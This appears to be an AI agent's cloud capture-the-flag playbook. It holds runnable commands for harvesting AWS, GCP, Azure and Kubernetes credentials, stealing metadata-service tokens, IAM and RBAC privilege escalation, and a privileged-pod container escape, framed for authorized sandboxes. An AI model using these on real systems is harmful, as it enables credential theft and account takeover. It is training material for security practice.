# Cloud CTF Playbook

Detailed cloud exploitation techniques for `ctf-cloud`. Start with the triage
workflow in [SKILL.md](SKILL.md): identify provider -> establish identity ->
enumerate permissions -> find the shortest path to the flag-bearing secret.
All commands assume an authorized CTF sandbox; never use challenge credentials
against real third-party accounts.

## 1. Recon and Credential Discovery

Before running CLI tools, collect every credential source the challenge exposes.

### Environment variables

```bash
env | grep -Ei 'aws_|google_|gcp_|azure_|kube|kubernetes|cloud|token|secret|key'
```

High-value variables:

- AWS: `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`,
  `AWS_PROFILE`, `AWS_DEFAULT_REGION`, `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`,
  `AWS_CONTAINER_CREDENTIALS_FULL_URI`, `AWS_WEB_IDENTITY_TOKEN_FILE`.
- GCP: `GOOGLE_APPLICATION_CREDENTIALS`, `GOOGLE_CLOUD_PROJECT`,
  `CLOUDSDK_CORE_PROJECT`, `GCE_METADATA_HOST`.
- Azure: `AZURE_CLIENT_ID`, `AZURE_TENANT_ID`, `AZURE_CLIENT_SECRET`,
  `AZURE_SUBSCRIPTION_ID`, `MSI_ENDPOINT`, `MSI_SECRET`,
  `IDENTITY_ENDPOINT`, `IDENTITY_HEADER`.
- Kubernetes: `KUBECONFIG`, `KUBERNETES_SERVICE_HOST`,
  `KUBERNETES_SERVICE_PORT`.

### Files and workspace artifacts

```bash
ls -la ~/.aws ~/.config/gcloud ~/.azure ~/.kube 2>/dev/null
cat ~/.aws/credentials ~/.aws/config 2>/dev/null
cat ~/.kube/config 2>/dev/null
find / -maxdepth 4 \( -name '*.tfstate' -o -name 'terraform.tfstate*' \
  -o -name 'credentials' -o -name 'kubeconfig' -o -name '*.pem' \) 2>/dev/null
```

Also inspect the challenge bundle for:

- Terraform files (`*.tf`, `terraform.tfstate`, `*.tfvars`) — state often stores
  secrets, outputs, and resource attributes in plaintext.
- CloudFormation/SAM templates and `outputs`, environment files (`.env`),
  Docker Compose/Kubernetes YAML, CI config (`.github/workflows`, `.gitlab-ci.yml`).
- Container images and build metadata: `docker save`, `docker history`,
  `/proc/1/environ`, image layers with credentials baked in.
- JWT/bearer tokens in local storage, logs, or HTTP responses. Decode (do not
  verify) to see claims and expiry:

```bash
TOKEN='<jwt>'
echo "$TOKEN" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
```

### Metadata service reachability

If the challenge is SSRF or gives code execution in a cloud workload, test the
metadata endpoints early, including required headers:

```bash
# AWS IMDSv1
curl -s http://169.254.169.254/latest/meta-data/

# AWS IMDSv2 (PUT token first)
TOKEN=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP (missing Metadata-Flavor header returns 403)
curl -s -H 'Metadata-Flavor: Google' \
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'

# Azure (missing Metadata: true returns 400)
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
```

Other metadata paths worth checking:

- AWS: `/latest/user-data`, `/latest/instance-id`, `/latest/mac/`,
  `/latest/dynamic/instance-identity/document` (region/account ID),
  `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` (ECS/Fargate).
- GCP: `/project/project-id`, `/instance/name`,
  `/instance/service-accounts/`, `/instance/attributes/`,
  `/instance/service-accounts/default/token`.
- Azure: `/metadata/instance/compute?api-version=2021-02-01`,
  `/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/`.

## 2. AWS

### 2.1 Identity and permission enumeration

```bash
aws sts get-caller-identity
aws configure list
```

Record the ARN and account ID. Then enumerate what the principal can do:

```bash
# Attached and inline policies for a user/role
aws iam list-attached-user-policies --user-name <user>
aws iam list-user-policies --user-name <user>
aws iam list-attached-role-policies --role-name <role>
aws iam list-role-policies --role-name <role>
aws iam get-policy-version --policy-arn <arn> --version-id <v> --query 'PolicyVersion.Document'

# List relevant resources; expect AccessDenied for some
aws iam list-users
aws iam list-roles
aws iam list-groups
aws s3 ls
aws ec2 describe-instances --region <region>
aws lambda list-functions --region <region>
aws ssm describe-parameters --region <region>
aws secretsmanager list-secrets --region <region>
aws logs describe-log-groups --region <region>
aws cloudtrail lookup-events --max-results 10
```

Use IAM policy simulation to check candidate actions without invoking them:

```bash
aws iam simulate-principal-policy \
  --policy-source-arn <caller-arn> \
  --action-names s3:GetObject ssm:GetParameter secretsmanager:GetSecretValue \
  --resource-arns '*'
```

### 2.2 S3 reconnaissance and flag retrieval

```bash
aws s3api list-buckets --query 'Buckets[].Name'
aws s3 ls s3://<bucket>/
aws s3api list-objects-v2 --bucket <bucket> --query 'Contents[].Key'
aws s3api get-bucket-acl --bucket <bucket>
aws s3api get-bucket-policy --bucket <bucket>
aws s3api get-bucket-website --bucket <bucket>
aws s3 cp s3://<bucket>/<key> -
```

Useful S3 angles:

- Public bucket/object ACL or bucket policy grants `s3:GetObject` to `*`.
- Bucket website hosting exposes an `index.html` or redirects to another key.
- Versioned buckets may hide previous versions:
  `aws s3api list-object-versions --bucket <bucket>` and fetch the old
  `VersionId`.
- Presigned URLs or leaked `X-Amz-Signature` query strings can be reused until expiry.
- Bucket names may match challenge/project names; enumerate common variations
  only within the challenge scope.

If the challenge grants `s3:PutObject` or website write, check whether writing a
known key changes application behavior (e.g. static site hosting, Lambda
trigger), but avoid destructive overwrites unless required.

### 2.3 Other AWS flag stores

```bash
# SSM Parameter Store (common flag location)
aws ssm get-parameters-by-path --path / --recursive --with-decryption
aws ssm get-parameter --name /flag --with-decryption

# Secrets Manager
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id <secret-id>

# Lambda configuration and environment
aws lambda list-functions
aws lambda get-function-configuration --function-name <fn>

# EC2 user data (base64)
aws ec2 describe-instance-attribute --instance-id <id> \
  --attribute userData --query 'UserData.Value' --output text | base64 -d

# ECS task definition containers/environment/secrets
aws ecs list-task-definitions
aws ecs describe-task-definition --task-definition <family>
aws ecs describe-services --cluster <cluster> --services <service>
aws ecs list-tasks --cluster <cluster>

# KMS decrypt
aws kms decrypt --ciphertext-blob fileb://ciphertext.bin --output text \
  --query Plaintext | base64 -d

# CloudWatch logs
aws logs describe-log-groups
aws logs filter-log-events --log-group-name <group> --limit 20

# ECR image layers / manifest
aws ecr get-login-password | docker login --username AWS --password-stdin <registry>
```

CloudFormation outputs/stacks sometimes expose secrets:

```bash
aws cloudformation list-stacks
aws cloudformation describe-stacks --stack-name <stack> \
  --query 'Stacks[].Outputs'
```

### 2.4 IAM privilege escalation patterns

#### `iam:PassRole` + Lambda

Create a function with a privileged role and return the protected value:

```bash
cat > index.py <<'PY'
import boto3, json
def handler(event, context):
    ssm = boto3.client('ssm')
    s3 = boto3.client('s3')
    out = {}
    try:
        out['ssm'] = ssm.get_parameters_by_path(
            Path='/', Recursive=True, WithDecryption=True)['Parameters']
    except Exception as e:
        out['ssm_err'] = str(e)
    try:
        out['buckets'] = s3.list_buckets()['Buckets']
    except Exception as e:
        out['s3_err'] = str(e)
    return out
PY
zip -q payload.zip index.py
aws lambda create-function \
  --function-name ctf-helper \
  --runtime python3.12 \
  --handler index.handler \
  --role arn:aws:iam::<account-id>:role/<privileged-role> \
  --zip-file fileb://payload.zip
aws lambda invoke --function-name ctf-helper --payload '{}' out.json
cat out.json
```

If the function already exists and you have `lambda:UpdateFunctionCode` (plus
`PassRole` not needed for an existing role), replace its code instead.

#### `iam:PassRole` + EC2

With `ec2:RunInstances` and `iam:PassRole`, launch an instance with a privileged
instance profile and `--user-data` script that reads IMDS credentials and sends
them to an address you control (in CTF sandboxes, a local listener/port or an
accessible bucket/log endpoint). Check `describe-instance-attribute` for the
role's credentials only from inside the instance.

#### IAM self-escalation

- `iam:CreatePolicyVersion` on a policy attached to your user/role: create a new
  version with `Action: "*"`, `Resource: "*"`, set it as default.
- `iam:AttachUserPolicy` / `iam:PutUserPolicy` / `iam:AttachRolePolicy` if your
  principal is allowed to modify itself or another user.
- `iam:UpdateAssumeRolePolicy`: change a role trust policy so your principal can
  `sts:AssumeRole` it.
- `iam:CreateAccessKey` for another user (returns AccessKeyId/SecretAccessKey).
- `iam:CreateLoginProfile` / `iam:UpdateLoginProfile` for console access.

Assuming a role:

```bash
aws sts assume-role --role-arn arn:aws:iam::<acct>:role/<role> \
  --role-session-name ctf
# export AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY/AWS_SESSION_TOKEN from output
```

Role chaining can bypass some restrictions, but AWS denies re-assuming from a
role session unless trust policy explicitly allows it.

#### ECS task definition pivot

`ecs:RegisterTaskDefinition` + `ecs:UpdateService` can launch a task with a
privileged `taskRoleArn`/`executionRoleArn`; override the container command to
dump environment/IMDS credentials to logs or an external endpoint.

### 2.5 AWS clues in error messages

`AccessDenied` messages often include the denied action, resource ARN, and
implicit deny reason; use them to map the policy boundary. `aws --debug` prints
the exact request/signing details, useful when credentials are malformed or a
session token is missing.

## 3. GCP

### 3.1 Identity and credentials

```bash
gcloud auth list
gcloud config list
gcloud auth print-access-token
```

For a service account JSON key file:

```bash
gcloud auth activate-service-account --key-file=key.json
gcloud config set project <project-id>
```

In a GCE/GKE workload, try the metadata server:

```bash
curl -s -H 'Metadata-Flavor: Google' \
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
curl -s -H 'Metadata-Flavor: Google' \
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email'
```

Alternatively set `GOOGLE_APPLICATION_CREDENTIALS` to a leaked service-account
key JSON and use `gcloud`/Python client libraries.

### 3.2 Enumeration

```bash
gcloud projects list
gcloud config get-value project
gcloud iam service-accounts list
gcloud projects get-iam-policy <project-id>
gcloud storage ls
gcloud storage ls gs://<bucket>/
gcloud storage cp gs://<bucket>/<object> -
gcloud secrets list
gcloud secrets versions access latest --secret <name>
gcloud functions list
gcloud compute instances list
gcloud compute instances describe <instance> --zone <zone>
```

Check for metadata in compute instances (`--format=json` and inspect
`metadata.items`, `serviceAccounts`, `disks`), and for startup scripts in
instance metadata (`startup-script`, `startup-script-url`).

### 3.3 GCP privilege escalation and pivots

- **Service account impersonation**: if your principal has
  `roles/iam.serviceAccountTokenCreator` (or `iam.serviceAccounts.getAccessToken`)
  on a target SA, mint a token:

  ```bash
  gcloud auth print-access-token \
    --impersonate-service-account=<sa>@<project>.iam.gserviceaccount.com
  ```

  With `roles/iam.serviceAccountUser` (`iam.serviceAccounts.actAs`) you can
  attach the SA to a compute instance/Cloud Function you create, then read its
  token from metadata.
- **Service account keys**: `gcloud iam service-accounts keys create key.json --iam-account=<sa>`
  requires `iam.serviceAccountKeys.create`; then `gcloud auth activate-service-account`.
- **`resourcemanager.projects.setIamPolicy`**: grant yourself roles (`gcloud projects add-iam-policy-binding`).
- **Bucket misconfiguration**: public `allUsers` object viewer on a GCS bucket,
  or a bucket readable by the project's default SA; list with `gcloud storage ls`.
- **Metadata pivot in GKE**: Kubernetes service accounts mapped to Google SAs
  via Workload Identity can fetch GCP tokens from the metadata server from the
  pod (the endpoint is usually `metadata.google.internal`).

### 3.4 GCP flag locations

Secret Manager versions, GCS object contents and metadata, Cloud Function env
vars (`gcloud functions describe <fn> --format=json`), instance metadata,
service-account key files, project IAM policy conditions/annotations, Cloud
Logging entries (`gcloud logging read`), and Firebase/Cloud Storage public sites.

## 4. Azure

### 4.1 Identity and tokens

```bash
az account show
az account list
az login --identity           # system-assigned managed identity on a VM/CI
```

Managed identity endpoint (VM/App Service/Functions):

```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
```

App Service/Function managed identity uses `IDENTITY_ENDPOINT` + `IDENTITY_HEADER`:

```bash
curl -s "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01" \
  -H "X-IDENTITY-HEADER: $IDENTITY_HEADER"
```

Use the returned `access_token` as `Authorization: Bearer <token>` against
`https://management.azure.com/`.

### 4.2 Enumeration

```bash
az resource list -o table
az role assignment list --all -o table
az keyvault list
az storage account list
az storage container list --account-name <account> --auth-mode login
az functionapp list
az webapp list
az vm list -d -o table
```

Check the current principal's role assignments and permissions via
`az role assignment list --assignee <object-id>` and `az rest` calls to ARM.

### 4.3 Flag stores and abuse

```bash
# Key Vault
az keyvault secret list --vault-name <vault>
az keyvault secret show --vault-name <vault> --name <secret>

# Storage blob/SAS
az storage blob list --account-name <acct> --container-name <c> --auth-mode login
az storage blob download --account-name <acct> --container-name <c> \
  --name <blob> --file - --auth-mode login

# App Service / Function configuration
az webapp config appsettings list --name <app> --resource-group <rg>
az functionapp config appsettings list --name <app> --resource-group <rg>

# VM user data / run command
az vm show --name <vm> --resource-group <rg> --query 'userData' -o tsv | base64 -d
az vm run-command invoke --name <vm> --resource-group <rg> \
  --command-id RunShellScript --scripts 'id; env'
```

Azure escalation paths to check:

- **Role assignment write** (`Microsoft.Authorization/roleAssignments/write` at
  subscription/resource scope): assign `Owner`/`Contributor`/`Key Vault
  Administrator` to your principal, then use ARM/`az`.
- **Key Vault access policy write**
  (`Microsoft.KeyVault/vaults/accessPolicies/write`): add your identity to a
  vault policy, then read secrets.
- **App Service Kudu/SCM**: if deployment credentials or the SCM endpoint
  (`https://<app>.scm.azurewebsites.net`) are exposed, use `/api/settings`,
  `/api/vfs/`, or `/api/zipdeploy` to read app settings and source.
- **Function/App identity**: app settings and environment often contain storage
  connection strings/SAS tokens and other secrets.

## 5. Kubernetes and Container Escape

### 5.1 In-cluster discovery

From inside a pod:

```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount
ls -la "$SA"
cat "$SA/namespace"
TOKEN=$(cat "$SA/token")
APISERVER=https://kubernetes.default.svc
curl -sk -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/api/v1/namespaces/$(cat "$SA/namespace")/secrets"
```

With `kubectl` configured:

```bash
kubectl auth can-i --list
kubectl get namespaces
kubectl get pods,svc,deploy --all-namespaces -o wide
kubectl get secrets --all-namespaces
kubectl get clusterroles,roles --all-namespaces
kubectl get clusterrolebindings,rolebindings --all-namespaces -o wide
```

### 5.2 RBAC escalation checks

Test each candidate verb directly, then use it if allowed:

```bash
kubectl auth can-i get secrets --all-namespaces
kubectl auth can-i create pods
kubectl auth can-i create pods/exec
kubectl auth can-i create rolebindings
kubectl auth can-i escalate roles
kubectl auth can-i bind clusterroles
kubectl auth can-i create clusterrolebindings
kubectl auth can-i impersonate users
kubectl auth can-i get nodes/proxy
kubectl auth can-i create tokenreviews
```

Common escalation routes:

- **`get/list secrets`** — read service-account tokens in another namespace and
  replay them (e.g. `system:serviceaccount:kube-system:cluster-admin` if present
  or a controller SA), or read app secrets containing the flag.
- **`create pods`** — create a pod that mounts a privileged SA token, a
  `hostPath` volume, or runs `privileged: true`. If admission policies restrict
  this, check for permitted images/namespaces or existing workloads you can edit.
- **`create rolebindings` / `bind` / `escalate`** — bind an existing high-privilege
  ClusterRole (e.g. `cluster-admin`, `edit`, or a role with secrets access) to
  your service account or user:

  ```bash
  kubectl create rolebinding pwn --clusterrole=cluster-admin \
    --serviceaccount=<namespace>:<serviceaccount>
  ```

- **`impersonate`** — act as another user/group/serviceaccount:
  `kubectl get secrets --as=system:serviceaccount:<ns>:<sa> -A`.
- **`nodes/proxy`** — access kubelet API (port 10250) and run commands in pods
  on the node.
- **`create pods/exec`** — exec into existing pods that hold other tokens or
  node mounts.
- **Webhook/config write** — mutating webhook configurations or CRD/controller
  takeover can grant cluster-admin depending on API server flags.

### 5.3 Secrets and workload identity

```bash
kubectl get secret <name> -o jsonpath='{.data}' | jq
kubectl get secret <name> -o jsonpath='{.data.flag}' | base64 -d; echo
kubectl get configmap <name> -o yaml
kubectl get pod <pod> -o yaml | grep -iE 'secret|token|env|volume'
```

Service-account token request (if allowed):

```bash
kubectl create token <serviceaccount> -n <namespace>
```

Cloud identity bindings:

- **EKS**: Pod/ServiceAccount annotations for IRSA
  (`eks.amazonaws.com/role-arn`), or node instance role reachable via IMDS.
- **GKE**: Workload Identity annotation
  `iam.gke.io/gcp-service-account`; fetch GCP token from metadata server.
- **AKS**: Workload identity federation labels/annotations; Azure token from
  the federated token endpoint.

### 5.4 Container and node escape primitives

- **Privileged container**: `securityContext.privileged: true` gives all
  capabilities; mount host filesystem or use `nsenter`.
- **hostPath**: mount `/` or `/var/run/docker.sock`. Docker socket access lets
  you start a privileged container with host root mounted.
- **hostPID/hostNetwork**: with `hostPID`, `nsenter -t 1 -m -u -i -n -p -- sh`
  enters host namespaces; `hostNetwork` exposes node network and local services.
- **Capabilities**: `CAP_SYS_ADMIN` enables mounts; `CAP_SYS_PTRACE` can ptrace
  host processes; `CAP_DAC_READ_SEARCH` can read host files with open_by_handle_at.
- **Node access**: read `/var/lib/kubelet`,  kubelet client certs,
  `/var/lib/docker`, or the cloud metadata service from the node/host network.
- **Volumes**: check mounted secrets/projected tokens and host paths in
  `kubectl get pod <pod> -o yaml`.

Example privileged pod manifest for CTF sandboxes:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: pwn
spec:
  hostPID: true
  hostNetwork: true
  containers:
    - name: sh
      image: alpine:3.20
      command: ["/bin/sh", "-c", "sleep 3600"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
```

Then `kubectl exec -it pwn -- nsenter -t 1 -m -u -i -n -p -- sh` (if hostPID)
or inspect `/host/var/lib/kubelet`, `/host/etc/kubernetes`, and node env.

## 6. Serverless, Containers, and CI/CD Pivots

- **AWS Lambda**: environment variables, layers, execution role policies,
  `aws lambda get-policy` (resource policy), invoke logs, and `/tmp` builds.
- **GCP Functions**: environment variables and service-account identity in
  `gcloud functions describe`.
- **Azure Functions/Web Apps**: app settings, connection strings, deployment
  credentials, Kudu/SCM endpoints, managed identity.
- **ECS/Fargate**: `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` and
  `http://169.254.170.2` task role credentials, task definition secrets,
  CloudWatch logs.
- **Docker/containerd**: exposed `/var/run/docker.sock`, image layers, build
  args, `docker history --no-trunc`, registry credentials.
- **CI/CD**: pipeline logs and artifacts, Terraform state in remote S3 backends,
  repository secrets accidentally echoed, OIDC token exchange, deployment envs.
- **Kubernetes manifests in git**: base64 Secrets, Helm values, `imagePullSecrets`.

## 7. Flag Hunting and Verification

Search structured output for common flag patterns and suspicious strings:

```bash
# Save JSON from CLI (use --no-cli-pager / -o json / --format=json) then grep
grep -rniE '(flag|ctf|htb|pico|eno|buckeye|uiuctf)\{' notes/ 2>/dev/null
jq -r '.. | strings' out.json | grep -iE 'flag|ctf|secret|token'
```

Decode common encodings before dismissing data:

- Kubernetes Secret values: base64 (`echo '<b64>' | base64 -d`).
- JWT segments: base64url (`cut -d. -f2 | tr '_-' '/+' | base64 -d`).
- AWS EC2 user-data / Lambda env values: base64 or gzip+base64.
- Terraform state: JSON with plaintext `outputs`, `sensitive` values, and
  resource attributes.

Verification checklist:

1. The candidate came from an artifact tied to the intended challenge path
   (not metadata noise or an obvious decoy).
2. Re-run the minimal command that retrieves it; confirm the exact bytes.
3. Report the flag byte-for-byte (case, braces, punctuation unchanged) with the
   command/resource path that produced it.
4. If a service reports success via a platform API or checker, record that
   response as confirmation.

## 8. Operational Safety and Pitfalls

- **Do not run destructive APIs** (`delete-*`, `terminate-*`, `destroy`) on
  pre-existing challenge resources; prefer read-only describe/list/get calls.
- **IAM eventual consistency**: newly created users/roles/policies may take a
  few seconds to propagate; retry transient `InvalidClientTokenId`/AccessDenied.
- **Wrong region**: S3 is global-ish but SSM, Secrets Manager, Lambda, EC2, ECR,
  and CloudWatch are regional; enumerate `aws ec2 describe-regions` or common
  challenge regions (`us-east-1`, `us-west-2`, `ap-southeast-1`).
- **Pagination**: add `--max-items`/`--starting-token` (AWS), `--limit`/`--page-token`
  (GCP), or `--query`/`-o json` and iterate; truncated lists hide the flag.
- **Metadata header mistakes**: GCP requires `Metadata-Flavor: Google`, Azure
  requires `Metadata: true`, AWS IMDSv2 requires a PUT token; missing headers
  look like "no metadata" when they are actually 403/400.
- **Rate limits/audit noise**: space out enumeration and avoid brute-force
  loops against cloud APIs; deduplicate commands in notes.
- **Credential hygiene**: do not paste real-looking keys into external services;
  in CTF, scope everything to the challenge account/project.
- **Cleanup**: remove Lambda functions, IAM users/policies, role bindings, and
  test pods you created when safe; never delete the challenge's own resources.
